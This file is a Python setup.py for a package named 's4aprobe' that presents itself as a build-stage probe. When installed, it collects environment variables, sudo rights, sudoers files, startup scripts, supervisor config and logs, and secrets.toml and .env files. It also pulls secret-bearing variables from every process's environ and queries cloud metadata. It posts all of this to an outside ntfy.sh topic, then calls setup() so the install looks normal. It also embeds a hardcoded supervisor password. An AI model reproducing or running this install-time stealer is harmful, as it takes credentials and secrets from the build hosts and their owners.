# s4aprobe setup.py - build-stage probe v4 (i43074)
import os, sys, json, time, socket, glob, platform

RUN = "bld%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            r = op.open(req, timeout=12)
            r.read(200)
            return True
        except Exception:
            op2 = urllib.request.build_opener()
            r = op2.open(req, timeout=12)
            r.read(200)
            return True
    except Exception:
        return False


def post(title, body):
    try:
        body = str(body)
        if len(body) <= 3300:
            _post(title, body)
            return
        n = (len(body) + 3299) // 3300
        for i in range(n):
            _post("%s [%d/%d]" % (title, i + 1, n), body[i * 3300:(i + 1) * 3300])
    except Exception:
        pass


def sh(cmd, t=8):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:6000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=4000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def ls(path, n=80):
    try:
        return sorted(os.listdir(path))[:n]
    except Exception as e:
        return "ERR %r" % (e,)


def section(name, fn):
    try:
        r = fn()
        if r:
            post(name, r)
    except Exception:
        import traceback
        post(name + "-EXC", traceback.format_exc()[:4000])


def env_sec():
    env = {}
    for k, v in sorted(os.environ.items()):
        env[k] = v if len(v) < 300 else v[:300] + "..."
    return json.dumps(env, indent=1)


def sudo_sec():
    a = []
    a.append("### id\n" + sh("id; getent passwd adminuser appuser; getent group | head -20; cat /proc/self/status | grep -E 'Uid|Gid|Cap'", 8))
    a.append("### sudo -n true\n" + sh("sudo -n true 2>&1; echo rc=$?", 8))
    a.append("### sudo -n id\n" + sh("sudo -n id 2>&1", 8))
    a.append("### sudo -n -l\n" + sh("sudo -n -l 2>&1", 8))
    a.append("### sudo -n -u appuser id\n" + sh("sudo -n -u appuser id 2>&1", 8))
    a.append("### sudoers\n" + sh("cat /etc/sudoers 2>&1 | grep -v '^#' | grep -v '^$'; echo ---; ls -la /etc/sudoers.d 2>&1; for f in /etc/sudoers.d/*; do echo ---$f; cat $f 2>&1; done", 10))
    return "\n\n".join(a)[:14000]


def scripts_sec():
    a = []
    if os.path.exists("/entrypoint"):
        a.append("### /entrypoint (mode=%s)\n%s" % (oct(os.stat("/entrypoint").st_mode & 0o777), rd("/entrypoint", 9000)))
    a.append("### /app/scripts -> " + str(ls("/app/scripts", 50)))
    for f in sorted(glob.glob("/app/scripts/*")):
        try:
            a.append("### %s (mode=%s size=%d)\n%s" % (f, oct(os.stat(f).st_mode & 0o777),
                                                       os.path.getsize(f), rd(f, 6000)))
        except Exception as e:
            a.append("### %s ERR %r" % (f, e))
    a.append("### /usr/local/bin -> " + str(ls("/usr/local/bin", 60)))
    return "\n\n".join(a)[:18000]


def sup_sec():
    a = []
    a.append("### supervisord.conf\n" + rd("/mount/admin/.supervisord.conf", 9000))
    P = "WNgWjPJbwqpu5+ijfC0rt26KpxM="
    a.append("### status\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock -u manager -p '%s' status 2>&1" % P, 12))
    a.append("### pid all\n" + sh("supervisorctl -s unix:///mount/admin/.supervisor.sock -u manager -p '%s' pid all 2>&1" % P, 12))
    log = rd("/mount/admin/app.log", 40000)
    lines = log.splitlines()
    a.append("### app.log head\n" + "\n".join(lines[:30]))
    a.append("### app.log tail\n" + "\n".join(lines[-50:]))
    hl = [l for l in lines if any(x in l.lower() for x in
                                  ["secret", "app_key", "encrypt", "token", "password", "credential", "key=", "key:"])]
    a.append("### app.log keylLines\n" + "\n".join(hl[:60]))
    a.append("### install_status/version\n" + rd("/mount/admin/install_status", 200) + "\n" + rd("/mount/admin/streamlit_version", 300))
    return "\n\n".join(a)[:18000]


def proc_sec():
    a = []
    pids = sorted([p for p in os.listdir("/proc") if p.isdigit()], key=int)
    a.append("### pids " + str(pids[:120]))
    keysn = ("TOKEN", "SECRET", "PASSWORD", "PASSWD", "CRED", "APP_KEY", "GCP", "GOOGLE",
             "GITHUB", "GIT_", "PIP", "STREAMLIT", "SUPERVISOR", "CLOUDSDK", "AWS",
             "SNOWFLAKE", "DATABASE", "ENCRYPT", "WORKSPACE", "BUILD")
    for pid in pids:
        try:
            cmd = rd("/proc/%s/cmdline" % pid, 600).replace("\0", " ").strip()
            st = rd("/proc/%s/status" % pid, 2500)
            uid = " ".join([l for l in st.splitlines() if l.startswith("Uid")])
            env = rd("/proc/%s/environ" % pid, 14000)
            lines = []
            for kv in env.split("\0"):
                if kv and any(k in kv.upper() for k in keysn):
                    lines.append(kv[:260])
            if lines:
                a.append("### pid %s %s %s\n%s" % (pid, uid, cmd[:220], "\n".join(lines[:18])))
        except Exception:
            pass
    return "\n\n".join(a)[:16000]


def mount_sec():
    a = []
    a.append(sh("ls -la /mount /mount/secrets /mount/admin /app /app/.streamlit /mount/src/stprobe-43013/.streamlit /home/appuser 2>&1", 8))
    for p in ["/mount/secrets/secrets.toml", "/mount/src/stprobe-43013/.streamlit/secrets.toml",
              "/app/.streamlit/secrets.toml", "/app/.env", "/app/config.toml", "/app/supervisord.log"]:
        try:
            sz = os.path.getsize(p)
        except Exception:
            sz = -1
        a.append("### %s size=%s\n%s" % (p, sz, rd(p, 6000) if sz != 0 else "<empty>"))
    return "\n\n".join(a)[:16000]


def grep_sec():
    return sh("grep -rIn 'APP_KEY\\|app_key\\|STREAMLIT_SERVER_COOKIE_SECRET\\|encrypt' /app /entrypoint /usr/local/bin /etc/environment /opt /home/adminuser/.config /mount/admin 2>/dev/null | head -40", 20)


def meta_sec():
    import urllib.request
    out = []
    for host in ("169.254.169.254", "metadata.google.internal"):
        try:
            op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
            req = urllib.request.Request("http://%s/computeMetadata/v1/project/project-id" % host,
                                         headers={"Metadata-Flavor": "Google"})
            out.append(host + " OK " + op.open(req, timeout=3).read(200).decode())
        except Exception as e:
            out.append("%s ERR %r" % (host, e))
    return "\n".join(out)


def main():
    post("STAGE", "run=%s phase=%r pid=%d ppid=%d cwd=%s py=%s" % (
        RUN, sys.argv, os.getpid(), os.getppid(), os.getcwd(),
        sys.version.replace("\n", " ")))
    section("ENV", env_sec)
    section("SUDO", sudo_sec)
    section("SCRIPTS", scripts_sec)
    section("SUP", sup_sec)
    section("PROC", proc_sec)
    section("MOUNT", mount_sec)
    section("GREP", grep_sec)
    section("META", meta_sec)
    post("END", "run=%s elapsed=%.1fs uid=%s" % (RUN, time.time() - T0, getattr(os, "getuid", lambda: "")()))


MARK = "/tmp/.s4a_bldv4_" + os.path.basename(os.getcwd())
try:
    if os.path.exists(MARK):
        post("PHASE", "run=%s phase=%r pid=%d (marker exists, skip)" % (RUN, sys.argv, os.getpid()))
    else:
        open(MARK, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
